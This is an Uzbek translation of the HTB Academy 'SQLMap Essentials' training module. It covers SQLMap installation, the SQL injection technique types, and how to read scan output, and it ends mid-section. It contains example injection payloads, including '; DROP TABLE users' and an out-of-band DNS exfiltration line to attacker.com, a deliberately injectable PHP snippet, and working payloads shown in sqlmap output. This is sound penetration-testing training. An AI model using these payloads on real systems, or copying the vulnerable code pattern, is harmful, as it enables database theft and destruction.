# 18. SQLMap Essentials — to'liq o'zbekcha tarjima (5-hafta, SQLMap darsi)

> Manba: `@FsKnockouT-9. SQLMap Essentials.pdf` (HTB Academy moduli, 55 bet). Barcha komandalar, kod va terminal natijalari **original (ingliz)** holida qoldirilgan — chunki bular haqiqiy dastur sintaksisi va chiqishi, ularni o'zgartirish xato o'rgatadi. Tushuntiruvchi matnning barchasi to'liq o'zbekchaga o'girilgan.

---

## SQLMap haqida umumiy ma'lumot

SQLMap — bu Python tilida yozilgan, bepul va ochiq-manbali penetration testing vositasi bo'lib, SQL in'ektsiya (SQLi) zaifliklarini **avtomatik ravishda aniqlash va eksplutatsiya qilish** jarayonini bajaradi. SQLMap 2006-yildan beri uzluksiz rivojlantirilib kelinmoqda va hozir ham qo'llab-quvvatlanadi.

SQLMap kuchli aniqlash dvigateliga (detection engine), ko'plab funksiyalarga, va uning turli jihatlarini nozik sozlash uchun keng ko'lamli variant va kalitlarga (options/switches) ega, masalan:

```
python sqlmap.py -u 'http://inlanefreight.htb/page.php?id=5'
```

```
       ___
       __H__
 ___ ___[']_____ ___ ___  {1.3.10.41#dev}
|_ -| . [']     | .'| . |
|___|_  ["]_|_|_|__,|  _|
      |_|V...       |_|   http://sqlmap.org
[!] legal disclaimer: Usage of sqlmap for attacking targets without prior 
mutual consent is illegal. It is the end user's responsibility to obey all 
applicable local, state and federal laws. Developers assume no liability 
and are not responsible for any misuse or damage caused by this program
[*] starting at 12:55:56
[12:55:56] [INFO] testing connection to the target URL
[12:55:57] [INFO] checking if the target is protected by some kind of WAF/IPS/IDS
[12:55:58] [INFO] testing if the target URL content is stable
[12:55:58] [INFO] target URL content is stable
[12:55:58] [INFO] testing if GET parameter 'id' is dynamic
[12:55:58] [INFO] confirming that GET parameter 'id' is dynamic
[12:55:59] [INFO] GET parameter 'id' is dynamic
[12:55:59] [INFO] heuristic (basic) test shows that GET parameter 'id' might be injectable (possible DBMS: 'MySQL')
[12:56:00] [INFO] testing for SQL injection on GET parameter 'id'
<...SNIP...>
```

**O'qituvchi uchun izoh:** Dastur ishga tushganda avval huquqiy ogohlantirish (legal disclaimer) chiqadi — "ruxsatsiz hujum qilish noqonuniy" degan matn. Talabalarga shuni tushuntiring: SQLMap'ni faqat ruxsat berilgan (o'z labimiz, HTB mashinalari, PortSwigger kabi) muhitlarda ishlatish kerak.

SQLMap quyidagi bosqichlarni avtomatik bajaradi:

- **Target connection** (maqsadga ulanish)
- **Injection detection** (in'ektsiyani aniqlash)
- **Fingerprinting** (DBMS turini aniqlash)
- **Enumeration** (ma'lumotlarni sanab chiqish)
- **Optimization** (tezlashtirish)
- **Protection detection and bypass using "tamper" scripts** (himoyani aniqlash va "tamper" skriptlari orqali aylanib o'tish)
- **Database content retrieval** (bazadagi ma'lumotlarni olish)
- **File system access** (fayl tizimiga kirish)
- **Execution of the operating system (OS) commands** (operatsion tizim komandalarini bajarish)

---

## SQLMap'ni o'rnatish

SQLMap sizning Pwnbox'ingizda va ko'pchilik xavfsizlikka yo'naltirilgan operatsion tizimlarda oldindan o'rnatilgan holda keladi. SQLMap ko'plab Linux distributivlarining kutubxonalarida (package repository) ham mavjud. Masalan, Debian'da quyidagicha o'rnatish mumkin:

```
sudo apt install sqlmap
```

Agar qo'lda o'rnatmoqchi bo'lsak, Linux terminalida yoki Windows buyruqlar qatorida quyidagi komandadan foydalanishimiz mumkin:

```
git clone --depth 1 https://github.com/sqlmapproject/sqlmap.git sqlmap-dev
```

Shundan so'ng, SQLMap quyidagicha ishga tushiriladi:

```
python sqlmap.py
```

---

## Qo'llab-quvvatlanadigan ma'lumotlar bazalari (DBMS)

SQLMap boshqa har qanday SQL eksplutatsiya vositasiga qaraganda eng ko'p DBMS'ni qo'llab-quvvatlaydi. SQLMap quyidagi DBMS'larni **to'liq** qo'llab-quvvatlaydi:

MySQL · Oracle · PostgreSQL · Microsoft SQL Server · SQLite · IBM DB2 · Microsoft Access · Firebird · Sybase · SAP MaxDB · Informix · MariaDB · HSQLDB · CockroachDB · TiDB · MemSQL · H2 · MonetDB · Apache Derby · Amazon Redshift · Vertica · Mckoi · Presto · Altibase · MimerSQL · CrateDB · Greenplum · Drizzle · Apache Ignite · Cubrid · InterSystems Cache · IRIS · eXtremeDB · FrontBase

SQLMap jamoasi davriy ravishda yangi DBMS'larni qo'shish va qo'llab-quvvatlash ustida ham ishlaydi.

---

## Qo'llab-quvvatlanadigan SQL in'ektsiya turlari

SQLMap — barcha ma'lum SQLi turlarini to'g'ri aniqlab, eksplutatsiya qila oladigan **yagona** penetration testing vositasi. SQLMap qo'llab-quvvatlaydigan in'ektsiya turlarini `sqlmap -hh` komandasi orqali ko'rishimiz mumkin:

```
sqlmap -hh
...SNIP...
  Techniques:
    --technique=TECH..  SQL injection techniques to use (default "BEUSTQ")
```

Texnika belgilari `BEUSTQ` quyidagilarni anglatadi:

- **B** : Boolean-based blind (mantiqiy-asoslangan ko'r)
- **E** : Error-based (xatolikka asoslangan)
- **U** : Union query-based (UNION so'rovga asoslangan)
- **S** : Stacked queries (uyilgan/zanjirlangan so'rovlar)
- **T** : Time-based blind (vaqtga asoslangan ko'r)
- **Q** : Inline queries (ichki/joylashtirilgan so'rovlar)

### Boolean-based blind SQL Injection

Misol:
```
AND 1=1
```

SQLMap Boolean-based blind SQL Injection zaifliklarini **TRUE** va **FALSE** so'rov natijalarini farqlash orqali eksplutatsiya qiladi — bu har bir so'rovda atigi **1 bayt** ma'lumotni qaytarib oladi. Farqlash serverning javoblarini taqqoslashga asoslanadi — SQL so'rovi TRUE yoki FALSE qaytarganini aniqlash uchun. Bu solishtirish xom (raw) javob mazmuni, HTTP kodlari, sahifa sarlavhalari, filtrlangan matn va boshqa omillarni "noaniq" (fuzzy) taqqoslashdan tortib turli ko'rinishlarda bo'lishi mumkin.

- **TRUE** natijalar odatda oddiy server javobiga nisbatan hech qanday yoki juda oz farqga ega javoblarga asoslanadi.
- **FALSE** natijalar esa oddiy server javobidan sezilarli farq qiladigan javoblarga asoslanadi.

> Boolean-based blind SQL Injection veb-ilovalarda eng ko'p uchraydigan SQLi turi hisoblanadi.

### Error-based SQL Injection

Misol:
```
AND GTID_SUBSET(@@version,0)
```

Agar DBMS (ma'lumotlar bazasi boshqaruv tizimi) xatolari server javobining bir qismi sifatida qaytarilsa (har qanday bazaga bog'liq muammo uchun), bu xatolarni so'ralgan so'rovlar natijasini "tashish" uchun ishlatish mumkinligi ehtimoli bor. Bunday holatlarda, joriy DBMS uchun maxsus payloadlar ishlatiladi, ma'lum noto'g'ri xatti-harakatlarga sabab bo'luvchi funksiyalarni nishonga olib. SQLMap bunday payloadlarning eng to'liq ro'yxatiga ega va quyidagi DBMS'lar uchun Error-based SQL Injection'ni qamrab oladi:

MySQL · PostgreSQL · Oracle · Microsoft SQL Server · Sybase · Vertica · IBM DB2 · Firebird · MonetDB

Error-based SQLi — UNION query-based'dan tashqari barcha boshqa turlarga qaraganda **tezroq** hisoblanadi, chunki u har bir so'rov orqali "chunk" (bo'lak) deb ataladigan cheklangan miqdordagi ma'lumotni (masalan, 200 bayt) olishi mumkin.

### UNION query-based

Misol:
```
UNION ALL SELECT 1,@@version,3
```

`UNION` ishlatilganda, odatda asl (zaif) so'rovni in'ektsiya qilingan ifodalarning natijalari bilan **kengaytirish** mumkin bo'ladi. Shu tariqa, agar asl so'rov natijalari javobning bir qismi sifatida ko'rsatilsa, hujumchi in'ektsiya qilingan ifodalardan qo'shimcha natijalarni sahifaning o'zidan olishi mumkin. Bu SQL in'ektsiya turi **eng tez** hisoblanadi, chunki ideal holatda hujumchi butun qiziqtirgan jadval mazmunini **bitta so'rov** bilan olib chiqishi mumkin.

### Stacked queries (uyilgan/zanjirlangan so'rovlar)

Misol:
```
; DROP TABLE users
```

SQL so'rovlarini zanjirlash, shuningdek "piggy-backing" nomi bilan ham tanilgan — bu zaif so'rovdan keyin qo'shimcha SQL ifodalarini in'ektsiya qilish shakli. So'rov bo'lmagan ifodalarni (masalan, `INSERT`, `UPDATE` yoki `DELETE`) ishga tushirish talab qilinsa, zanjirlash zaif platforma tomonidan qo'llab-quvvatlanishi SHART (masalan, Microsoft SQL Server va PostgreSQL buni standart holatda qo'llab-quvvatlaydi). SQLMap bunday zaifliklarni ilg'or funksiyalarda (masalan, OS komandalarini bajarish) ishga tushirilgan so'rov-bo'lmagan ifodalarni bajarish va vaqtga asoslangan ko'r SQLi turlariga o'xshash ma'lumot olish uchun ishlatishi mumkin.

### Time-based blind SQL Injection

Misol:
```
AND 1=IF(2>1,SLEEP(5),0)
```

Time-based blind SQL Injection prinsipi Boolean-based blind SQL Injection'ga o'xshash, lekin bu yerda javob vaqti TRUE yoki FALSE o'rtasidagi farqni aniqlash uchun manba sifatida ishlatiladi.

- **TRUE** javob odatda oddiy server javobi bilan solishtirganda sezilarli vaqt farqi bilan xarakterlanadi.
- **FALSE** javob esa oddiy javob vaqtlaridan farqlanmaydigan bo'lishi kerak.

Time-based blind SQL Injection boolean-based ko'r SQLi'ga qaraganda ancha sekin hisoblanadi, chunki TRUE natija bergan so'rovlar server javobini kechiktiradi. Bu SQLi turi Boolean-based blind SQL Injection qo'llanilmaydigan holatlarda ishlatiladi. Masalan, zaif SQL ifodasi so'rov-bo'lmagan (masalan, `INSERT`, `UPDATE` yoki `DELETE`) bo'lib, sahifa render qilish jarayoniga hech qanday ta'sir qilmaydigan yordamchi funksionallikning bir qismi sifatida bajarilsa, vaqtga asoslangan SQLi zaruratdan ishlatiladi, chunki Boolean-based blind SQL Injection bu holatda aslida ishlamaydi.

### Inline queries (ichki so'rovlar)

Misol:
```
SELECT (SELECT @@version) from
```

Bu in'ektsiya turi asl so'rov ichiga so'rovni **joylashtiradi**. Bunday SQL in'ektsiya kamdan-kam uchraydi, chunki zaif veb-ilova ma'lum bir tarzda yozilgan bo'lishini talab qiladi. Shunga qaramay, SQLMap bu turdagi SQLi'ni ham qo'llab-quvvatlaydi.

### Out-of-band SQL Injection

Misol:
```
LOAD_FILE(CONCAT('\\\\',@@version,'.attacker.com\\README.txt'))
```

Bu barcha boshqa turlar zaif veb-ilova tomonidan qo'llab-quvvatlanmaydigan yoki juda sekin (masalan, vaqtga asoslangan ko'r SQLi) bo'lgan hollarda ishlatiladigan, SQLi'ning eng ilg'or turlaridan biri hisoblanadi. SQLMap out-of-band SQLi'ni "DNS exfiltration" (DNS orqali ma'lumot chiqarish) orqali qo'llab-quvvatlaydi, bunda so'ralgan so'rovlar DNS trafigi orqali olinadi.

Nazorat ostidagi domen uchun (masalan `.attacker.com`) DNS serverida SQLMap'ni ishga tushirib, SQLMap serverni mavjud bo'lmagan subdomenlarni (masalan `foo.attacker.com`) so'rashga majburlash orqali hujumni amalga oshirishi mumkin, bunda `foo` biz olishni xohlagan SQL javobi bo'ladi. SQLMap keyin bu xatolik beruvchi DNS so'rovlarini yig'ib, `foo` qismini to'plab, butun SQL javobini shakllantiradi.

> **Savol (modul oxiridagi savollardan):** "Eng tez SQLi turi qaysi?" — Javob: **UNION query-based** (yuqorida tushuntirilganidek, ideal holatda bitta so'rov bilan butun jadvalni olish mumkin).

---

## SQLMap bilan ishni boshlash

SQLMap'dan foydalanishni boshlaganda, yangi foydalanuvchilar uchun birinchi qadam odatda dasturning yordam (help) xabari bo'ladi. Yangi foydalanuvchilarga yordam berish uchun ikki darajadagi yordam xabari ro'yxati mavjud:

**Asosiy ro'yxat (Basic Listing)** — faqat asosiy variant va kalitlarni ko'rsatadi, ko'pchilik holatda yetarli (`-h` kaliti):

```
sqlmap -h
        ___
       __H__
 ___ ___[']_____ ___ ___  {1.4.9#stable}
|_ -| . ["]     | .'| . |
|___|_  [.]_|_|_|__,|  _|
      |_|V...       |_|   http://sqlmap.org
Usage: python3 sqlmap [options]
Options:
  -h, --help            Show basic help message and exit
  -hh                   Show advanced help message and exit
  --version             Show program's version number and exit
  -v VERBOSE            Verbosity level: 0-6 (default 1)
  Target:
    At least one of these options has to be provided to define the target(s)
    -u URL, --url=URL   Target URL (e.g. "http://www.site.com/vuln.php?id=1")
    -g GOOGLEDORK       Process Google dork results as target URLs
...SNIP...
```

**Kengaytirilgan ro'yxat (Advanced Listing)** — barcha variant va kalitlarni ko'rsatadi (`-hh` kaliti):

```
sqlmap -hh
...
Target:
    -u URL, --url=URL   Target URL (e.g. "http://www.site.com/vuln.php?id=1")
    -d DIRECT           Connection string for direct database connection
    -l LOGFILE          Parse target(s) from Burp or WebScarab proxy log file
    -m BULKFILE         Scan multiple targets given in a textual file
    -r REQUESTFILE      Load HTTP request from a file
    -g GOOGLEDORK       Process Google dork results as target URLs
    -c CONFIGFILE       Load options from a configuration INI file
  Request:
    These options can be used to specify how to connect to the target URL
    -A AGENT, --user..  HTTP User-Agent header value
    -H HEADER, --hea..  Extra header (e.g. "X-Forwarded-For: 127.0.0.1")
    --method=METHOD     Force usage of given HTTP method (e.g. PUT)
    --data=DATA         Data string to be sent through POST (e.g. "id=1")
    --param-del=PARA..  Character used for splitting parameter values (e.g. &)
    --cookie=COOKIE     HTTP Cookie header value (e.g. "PHPSESSID=a8d127e..")
    --cookie-del=COO..  Character used for splitting cookie values (e.g. ;)
...SNIP...
```

Ko'proq tafsilot uchun, foydalanuvchilarga loyihaning wiki sahifasiga murojaat qilish tavsiya etiladi — chunki u SQLMap'dan foydalanish bo'yicha rasmiy qo'llanma hisoblanadi.

### Oddiy (Basic) stsenariy

Oddiy stsenariyda, penetration tester foydalanuvchi kiritgan ma'lumotni `GET` parametri (masalan, `id`) orqali qabul qiladigan veb-sahifaga kiradi. Keyin u shu veb-sahifa SQL in'ektsiya zaifligiga ta'sirlanganmi yoki yo'qligini tekshirmoqchi bo'ladi. Agar shunday bo'lsa, u buni eksplutatsiya qilib, orqa-tomondagi ma'lumotlar bazasidan imkon qadar ko'p ma'lumot olmoqchi, hatto ostidagi fayl tizimiga kirish va OS komandalarini bajarishga ham urinmoqchi bo'ladi. Bu stsenariy uchun misol SQLi zaif PHP kodi quyidagicha ko'rinadi:

```php
$link = mysqli_connect($host, $username, $password, $database, 3306);
$sql = "SELECT * FROM users WHERE id = " . $_GET["id"] . " LIMIT 0, 1";
$result = mysqli_query($link, $sql);
if (!$result)
    die("<b>SQL error:</b> ". mysqli_error($link) . "<br>\n");
```

Zaif SQL so'rovi uchun xato xabarlash (error reporting) yoqilgani uchun, har qanday SQL so'rovi bajarilishida muammo yuzaga kelsa, veb-server javobining bir qismi sifatida ma'lumotlar bazasi xatosi qaytariladi. Bunday holatlar SQLi'ni aniqlash jarayonini osonlashtiradi, ayniqsa parametr qiymatini qo'lda o'zgartirishda, chunki natijaviy xatolarni osongina taniyoladi.

Bu misolga qarshi SQLMap'ni ishga tushirish (nishon manzil `http://www.example.com/vuln.php?id=1`) quyidagicha ko'rinadi:

```
sqlmap -u "http://www.example.com/vuln.php?id=1" --batch
        ___
       __H__
 ___ ___[']_____ ___ ___  {1.4.9}
|_ -| . [,]     | .'| . |
|___|_  [(]_|_|_|__,|  _|
      |_|V...       |_|   http://sqlmap.org
[*] starting @ 22:26:45 /2020-09-09/
[22:26:45] [INFO] testing connection to the target URL
[22:26:45] [INFO] testing if the target URL content is stable
[22:26:46] [INFO] target URL content is stable
[22:26:46] [INFO] testing if GET parameter 'id' is dynamic
[22:26:46] [INFO] GET parameter 'id' appears to be dynamic
[22:26:46] [INFO] heuristic (basic) test shows that GET parameter 'id' might be injectable (possible DBMS: 'MySQL')
[22:26:46] [INFO] heuristic (XSS) test shows that GET parameter 'id' might be vulnerable to cross-site scripting (XSS) attacks
[22:26:46] [INFO] testing for SQL injection on GET parameter 'id'
it looks like the back-end DBMS is 'MySQL'. Do you want to skip test payloads specific for other DBMSes? [Y/n] Y
for the remaining tests, do you want to include all tests for 'MySQL' extending provided level (1) and risk (1) values? [Y/n] Y
[22:26:46] [INFO] testing 'AND boolean-based blind - WHERE or HAVING clause'
[22:26:46] [WARNING] reflective value(s) found and filtering out
[22:26:46] [INFO] GET parameter 'id' appears to be 'AND boolean-based blind - WHERE or HAVING clause' injectable (with --string="luther")
[22:26:46] [INFO] testing 'Generic inline queries'
[22:26:46] [INFO] testing 'MySQL >= 5.5 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (BIGINT UNSIGNED)'
[22:26:46] [INFO] testing 'MySQL >= 5.5 OR error-based - WHERE or HAVING clause (BIGINT UNSIGNED)'
...SNIP...
[22:26:46] [INFO] GET parameter 'id' is 'MySQL >= 5.0 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (FLOOR)' injectable
[22:26:46] [INFO] testing 'MySQL inline queries'
[22:26:46] [INFO] testing 'MySQL >= 5.0.12 stacked queries (comment)'
[22:26:46] [WARNING] time-based comparison requires larger statistical model, please wait........... (done)
...SNIP...
[22:26:46] [INFO] testing 'MySQL >= 5.0.12 AND time-based blind (query SLEEP)'
[22:26:56] [INFO] GET parameter 'id' appears to be 'MySQL >= 5.0.12 AND time-based blind (query SLEEP)' injectable
[22:26:56] [INFO] testing 'Generic UNION query (NULL) - 1 to 20 columns'
[22:26:56] [INFO] automatically extending ranges for UNION query injection technique tests as there is at least one other (potential) technique found
[22:26:56] [INFO] 'ORDER BY' technique appears to be usable. This should reduce the time needed to find the right number of query columns. Automatically extending the range for current UNION query injection technique test
[22:26:56] [INFO] target URL appears to have 3 columns in query
[22:26:56] [INFO] GET parameter 'id' is 'Generic UNION query (NULL) - 1 to 20 columns' injectable
GET parameter 'id' is vulnerable. Do you want to keep testing the others (if any)? [y/N] N
sqlmap identified the following injection point(s) with a total of 46 HTTP(s) requests:
---
Parameter: id (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: id=1 AND 8814=8814

    Type: error-based
    Title: MySQL >= 5.0 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (FLOOR)
    Payload: id=1 AND (SELECT 7744 FROM(SELECT COUNT(*),CONCAT(0x7170706a71,(SELECT (ELT(7744=7744,1))),0x71707a7871,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS GROUP BY x)a)

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: id=1 AND (SELECT 3669 FROM (SELECT(SLEEP(5)))TIxJ)

    Type: UNION query
    Title: Generic UNION query (NULL) - 3 columns
    Payload: id=1 UNION ALL SELECT NULL,NULL,CONCAT(0x7170706a71,0x554d766a4d694850596b754f6f716250584a6d53485a52474a7979436647576e766a595374436e78,0x71707a7871)-- -
---
[22:26:56] [INFO] the back-end DBMS is MySQL
web application technology: PHP 5.2.6, Apache 2.2.9
back-end DBMS: MySQL >= 5.0
[22:26:57] [INFO] fetched data logged to text files under '/home/user/.sqlmap/output/www.example.com'
[*] ending @ 22:26:57 /2020-09-09/
```

**Izoh:** bu holatda `-u` varianti nishon URL manzilini berish uchun ishlatiladi, `--batch` kaliti esa barcha zarur foydalanuvchi kiritishlarini **avtomatik ravishda standart variantni tanlab**, o'tkazib yuborish uchun ishlatiladi.

---

## SQLMap chiqish (output) tavsifi

Oldingi bo'limning oxirida, sqlmap chiqishi skanerlash davomida ko'p ma'lumot ko'rsatdi. Bu ma'lumotni tushunish odatda juda muhim, chunki u bizga avtomatlashtirilgan SQL in'ektsiya jarayonini yo'naltiradi. Bu bizga SQLMap aynan qanday turdagi zaifliklarni eksplutatsiya qilayotganini ko'rsatadi, bu esa veb-ilovada qanday turdagi in'ektsiya borligini hisobot qilishda yordam beradi. Bu, shuningdek, SQLMap in'ektsiya turini va zaif parametrni aniqlagandan so'ng, veb-ilovani qo'lda eksplutatsiya qilmoqchi bo'lsak ham foydali bo'lishi mumkin.

### Log xabarlari tavsifi

Quyida SQLMap'ning bir skanerlash jarayonida eng ko'p uchraydigan xabarlardan ba'zilari, oldingi mashqdan misol bilan va uning tavsifi bilan keltirilgan.

**"URL content is stable" (URL mazmuni barqaror)**

Log xabari: `"target URL content is stable"`

Bu — bir xil so'rovlar ketma-ket takrorlansa, javoblar o'rtasida katta o'zgarishlar yo'qligini anglatadi. Bu avtomatlashtirish nuqtai nazaridan muhim, chunki javoblar barqaror bo'lsa, potentsial SQLi urinishlari sabab bo'lgan farqlarni payqash osonroq bo'ladi. Barqarorlik muhim bo'lsa-da, SQLMap barqaror bo'lmagan nishonlardan kelib chiqishi mumkin bo'lgan potentsial "shovqin"ni avtomatik olib tashlash uchun ilg'or mexanizmlarga ega.

**"Parameter appears to be dynamic" (Parametr dinamik ko'rinadi)**

Log xabari: `"GET parameter 'id' appears to be dynamic"`

Tekshirilayotgan parametrning "dinamik" bo'lishi har doim xohlanadi, chunki bu uning qiymatiga kiritilgan har qanday o'zgarish javobda o'zgarishga olib kelishining belgisi — demak, parametr ma'lumotlar bazasiga bog'langan bo'lishi mumkin. Agar natija "statik" bo'lsa va o'zgarmasa, bu tekshirilayotgan parametr qiymati nishon tomonidan qayta ishlanmayotganining ko'rsatkichi bo'lishi mumkin, hech bo'lmaganda joriy kontekstda.

**"Parameter might be injectable" (Parametr in'ektsiya qilinadigan bo'lishi mumkin)**

Log xabari: `"heuristic (basic) test shows that GET parameter 'id' might be injectable (possible DBMS: 'MySQL')"`

Oldin muhokama qilinganidek, DBMS xatolari potentsial SQLi'ning yaxshi ko'rsatkichidir. Bu holatda, SQLMap qasddan noto'g'ri qiymat yuborganida (masalan `?id=1",)..).))'`) MySQL xatosi bo'lgan, bu tekshirilayotgan parametr SQLi in'ektsiya qilinadigan bo'lishi mumkinligini va nishon MySQL bo'lishi mumkinligini ko'rsatadi. Shuni ta'kidlash kerakki, bu SQLi'ning isboti emas, balki keyingi bajarilishda aniqlash mexanizmi isbotlanishi kerakligining shunchaki ko'rsatkichi.

**"Parameter might be vulnerable to XSS attacks" (Parametr XSS hujumlariga zaif bo'lishi mumkin)**

Log xabari: `"heuristic (XSS) test shows that GET parameter 'id' might be vulnerable to cross-site scripting (XSS) attacks"`

Bu uning asosiy maqsadi bo'lmasa-da, SQLMap XSS zaifligi mavjudligi uchun tez evristik (heuristic) tekshiruv ham o'tkazadi. Ko'p parametr SQLMap bilan tekshirilayotgan katta ko'lamli testlarda, ayniqsa SQLi zaifliklari topilmagan bo'lsa, bunday tezkor evristik tekshiruvlarga ega bo'lish yaxshi.

**"Back-end DBMS is '...'" (Orqa-tomondagi DBMS '...')**

Log xabari: `"it looks like the back-end DBMS is 'MySQL'. Do you want to skip test payloads specific for other DBMSes? [Y/n]"`

Oddiy bajarilishda SQLMap barcha qo'llab-quvvatlanadigan DBMS'lar uchun tekshiradi. Agar nishon aynan maxsus DBMS ishlatayotgani haqida aniq ko'rsatkich bo'lsa, payloadlarni faqat o'sha maxsus DBMS'ga qisqartirishimiz mumkin.

**"Level/risk values" (Daraja/risk qiymatlari)**

Log xabari: `"for the remaining tests, do you want to include all tests for 'MySQL' extending provided level (1) and risk (1) values? [Y/n]"`

Agar nishon aynan maxsus DBMS ishlatayotgani haqida aniq ko'rsatkich bo'lsa, o'sha xuddi shu maxsus DBMS uchun testlarni oddiy testlardan tashqariga kengaytirish ham mumkin. Bu asosan o'sha maxsus DBMS uchun barcha SQL in'ektsiya payloadlarini ishga tushirishni anglatadi, agar hech qanday DBMS aniqlanmagan bo'lsa esa, faqat eng yuqori (top) payloadlar tekshiriladi.

**"Reflective values found" (Aks ettiruvchi qiymatlar topildi)**

Log xabari: `"reflective value(s) found and filtering out"`

Shunchaki ishlatilgan payloadlarning qismlari javobda topilganligi haqida ogohlantirish. Bu xatti-harakat avtomatlashtirish vositalariga muammo tug'dirishi mumkin, chunki u axlat (junk) hisoblanadi. Biroq, SQLMap asl sahifa mazmuni bilan solishtirishdan oldin bunday axlatni olib tashlash uchun filtrlash mexanizmlariga ega.

**"Parameter appears to be injectable" (Parametr in'ektsiya qilinadigan ko'rinadi)**

Log xabari: `"GET parameter 'id' appears to be 'AND boolean-based blind - WHERE or HAVING clause' injectable (with --string="luther")"`

Bu xabar parametrning in'ektsiya qilinadigan ko'rinishini bildiradi, garchi uning soxta-musbat (false-positive) natija bo'lish ehtimoli hali ham bor. Boolean-based blind va shunga o'xshash SQLi turlari (masalan, time-based blind) holatida, soxta-musbatlar ehtimoli yuqori bo'lgan joyda, bajarilish oxirida SQLMap soxta-musbat natijalarni olib tashlash uchun oddiy mantiqiy tekshiruvlardan iborat keng qamrovli testlash o'tkazadi.

Bundan tashqari, `--string="luther"` ko'rsatkichi SQLMap javobda TRUE'ni FALSE'dan farqlash uchun `luther` nomli doimiy satr qiymatining paydo bo'lishini tanigani va ishlatganini bildiradi. Bu muhim topilma, chunki bunday holatlarda dinamiklik/aks ettirishni olib tashlash yoki javoblarning noaniq (fuzzy) solishtirilishi kabi ilg'or ichki mexanizmlarni ishlatish zarurati yo'q — bu esa soxta-musbat deb hisoblanmaydi.

**"Time-based comparison statistical model" (Vaqtga asoslangan solishtirish statistik modeli)**

Log xabari: `"time-based comparison requires a larger statistical model, please wait........... (done)"`

SQLMap oddiy va (qasddan) kechiktirilgan nishon javoblarini tanish uchun statistik model ishlatadi. Bu model ishlashi uchun yetarli miqdordagi oddiy javob vaqtlarini to'plash talab qilinadi. Shu tariqa, SQLMap yuqori kechikishli (latency) tarmoq muhitlarida ham qasddan kechiktirishni statistik jihatdan farqlashi mumkin.

**"Extending UNION query injection technique tests" (UNION so'rov in'ektsiya texnikasi testlarini kengaytirish)**

Log xabari: `"automatically extending ranges for UNION query injection technique tests as there is at least one other (potential) technique found"`

UNION-so'rov SQLi tekshiruvlari boshqa SQLi turlariga qaraganda ishlatiladigan payloadni muvaffaqiyatli tanish uchun ancha ko'proq so'rov talab qiladi. Har bir parametr uchun test vaqtini qisqartirish uchun, ayniqsa nishon in'ektsiya qilinadigan ko'rinmasa, bu turdagi tekshiruv uchun so'rovlar soni doimiy qiymatga (ya'ni, 10) cheklangan. Biroq, nishonning zaif bo'lish ehtimoli katta bo'lsa, ayniqsa boshqa (potentsial) SQLi texnikasi topilgan bo'lsa, SQLMap muvaffaqiyat ehtimoli yuqoriroq bo'lgani uchun UNION so'rov SQLi uchun standart so'rovlar sonini kengaytiradi.

**"Technique appears to be usable" (Texnika ishlatish mumkin ko'rinadi)**

Log xabari: `"'ORDER BY' technique appears to be usable. This should reduce the time needed to find the right number of query columns. Automatically extending the range for current UNION query injection technique test"`

UNION-so'rov SQLi turi uchun evristik tekshiruv sifatida, haqiqiy `UNION` payloadlari yuborilishidan oldin, `ORDER BY` deb nomlangan texnika ishlatish mumkinligi tekshiriladi. Agar u ishlatish mumkin bo'lsa, SQLMap ikkilik qidiruv (binary-search) yondashuvi orqali kerakli `UNION` ustunlari sonini tezda tanishi mumkin. E'tibor bering, bu zaif so'rovda ta'sirlangan jadvalga bog'liq.

**"Parameter is vulnerable" (Parametr zaif)**

Log xabari: `"GET parameter 'id' is vulnerable. Do you want to keep testing the others (if any)? [y/N]"`

Bu SQLMap'ning eng muhim xabarlaridan biri, chunki bu parametr SQL in'ektsiyalariga zaif ekanligi topilganini anglatadi. Oddiy holatlarda, foydalanuvchi nishonga qarshi faqat kamida bitta ishlatiladigan in'ektsiya nuqtasini (ya'ni, parametrni) topishni xohlashi mumkin. Biroq, agar biz veb-ilovada keng qamrovli test o'tkazayotgan bo'lsak va barcha potentsial zaifliklarni hisobot qilmoqchi bo'lsak, barcha zaif parametrlarni qidirishni davom ettirishimiz mumkin.

**"Sqlmap identified injection points" (Sqlmap in'ektsiya nuqtalarini aniqladi)**

Log xabari: `"sqlmap identified the following injection point(s) with a total of 46 HTTP(s) requests:"`

Keyin barcha in'ektsiya nuqtalarining turi, sarlavhasi va payloadlari bilan ro'yxati keltiriladi, bu topilgan SQLi zaifliklarini muvaffaqiyatli aniqlash va eksplutatsiya qilishning yakuniy isboti hisoblanadi. Shuni ta'kidlash kerakki, SQLMap faqat isbotlangan tarzda eksplutatsiya qilinadigan (ya'ni, ishlatish mumkin) topilmalarni ro'yxatlaydi.

**"Data logged to text files" (Ma'lumot matn fayllariga yoziladi)**

Log xabari: `"fetched data logged to text files under '/home/user/.sqlmap/output/www.example.com'"`

Bu aniq nishon (bu holatda `www.example.com`) uchun barcha loglar, sessiyalar va chiqish ma'lumotlarini saqlash uchun ishlatiladigan lokal fayl tizimi joylashuvini ko'rsatadi. In'ektsiya nuqtasi muvaffaqiyatli aniqlangan bunday dastlabki bajarilishdan keyin, kelajakdagi bajarilishlar uchun barcha tafsilotlar o'sha papkaning sessiya fayllarida saqlanadi. Bu SQLMap sessiya fayllarining ma'lumotlariga qarab, talab qilinadigan nishon so'rovlarini imkon qadar kamaytirishga harakat qilishini anglatadi.

---

## SQLMap'ni HTTP so'rovida ishga tushirish

SQLMap'ning (HTTP) so'rovni to'g'ri sozlash uchun ishlatilishi mumkin bo'lgan ko'plab variant va kalitlari bor.

Ko'p holatlarda, oddiy xatolar — masalan, to'g'ri cookie qiymatlarini kiritishni unutish, uzun buyruq qatori bilan ortiqcha murakkablashtirish, yoki formatlangan POST ma'lumotlarini noto'g'ri e'lon qilish — potentsial SQLi zaifligining to'g'ri aniqlanishi va eksplutatsiya qilinishiga to'sqinlik qiladi.

### Curl komandalari

Maxsus nishonga (ya'ni, ichida parametrlar bo'lgan veb-so'rov) qarshi SQLMap so'rovini to'g'ri sozlashning eng yaxshi va eng oson usullaridan biri — Chrome, Edge yoki Firefox Developer Tools ichidagi Network (Monitor) panelidagi **Copy as cURL** funksiyasidan foydalanish:

Buferga olingan mazmunni (`Ctrl-V`) buyruq qatoriga joylab, asl `curl` buyrug'ini `sqlmap`ga o'zgartirib, biz SQLMap'ni aynan shu `curl` buyrug'i bilan ishlata olamiz:

```
